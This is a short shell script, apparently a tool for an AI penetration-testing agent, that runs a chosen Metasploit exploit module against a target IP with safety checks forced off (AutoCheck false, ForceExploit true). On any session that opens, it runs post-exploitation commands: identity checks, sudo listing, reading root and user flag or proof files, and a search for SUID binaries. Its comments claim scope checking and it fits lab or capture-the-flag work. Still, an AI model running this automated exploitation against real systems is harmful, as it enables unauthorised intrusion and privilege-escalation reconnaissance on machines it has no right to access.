#!/bin/sh
# Run ONE Metasploit module against an in-scope target, non-interactively, and prove
# code execution by running read-only commands on any session that opens.
#
# Uses BIND payloads by default (the agent connects TO the target's shell, which works
# even when a reverse callback can't cross a NAT boundary). The agent only ever calls
# this with a module+payload from its curated map, against a target the sandbox already
# checked against scope.
#
# Usage: msf-run <target-ip> <exploit/module> [payload] [lport] [target-index]
set -u
target="$1"
module="$2"
payload="${3:-}"
lport="${4:-4444}"
tidx="${5:-}"

lhost=$(ip route get "$target" 2>/dev/null | grep -oE 'src [0-9.]+' | awk '{print $2}')
[ -z "$lhost" ] && lhost=$(hostname -I 2>/dev/null | awk '{print $1}')
echo "[msf-run] module=$module payload=$payload target=$target lhost=$lhost lport=$lport tidx=$tidx"

# Set the payload FIRST (right after `use`): a module's valid options depend on the chosen
# payload, so ordering it before RHOSTS/LHOST avoids "unknown option" rejections. A target
# index pins the right exploit target when a module offers several.
pcmd=""
[ -n "$payload" ] && pcmd="set PAYLOAD $payload;"
tcmd=""
[ -n "$tidx" ] && tcmd="set TARGET $tidx;"

# AutoCheck/ForceExploit only matter for modules that ship a check (they print a harmless
# "Unknown datastore option" on ones that don't). run -z backgrounds the session; sessions
# -c runs a command on the command shell (lowercase -c == shell; -C would be Meterpreter).
# Hard time limit: a brute-force module (e.g. trans2open) with a wrong payload can otherwise
# spin for many minutes. 150s is enough for the real modules to open a session.
timeout --signal=KILL 150 msfconsole -q -x "\
use $module; \
$pcmd \
$tcmd \
set RHOSTS $target; \
set LHOST $lhost; \
set LPORT $lport; \
set ConnectTimeout 15; \
set AutoCheck false; \
set ForceExploit true; \
run -z; \
sleep 14; \
sessions -l; \
sessions -c 'id; uname -a; hostname; whoami'; \
sleep 3; \
sessions -c 'echo ===SUDO===; sudo -n -l 2>/dev/null; echo ===FLAGS===; cat /root/root.txt /root/proof.txt /root/flag.txt /home/*/user.txt /home/*/local.txt /home/*/flag.txt 2>/dev/null; echo ===SUID===; find / -perm -4000 -type f 2>/dev/null | head -25'; \
sleep 5; \
sessions -K; \
exit -y" 2>&1
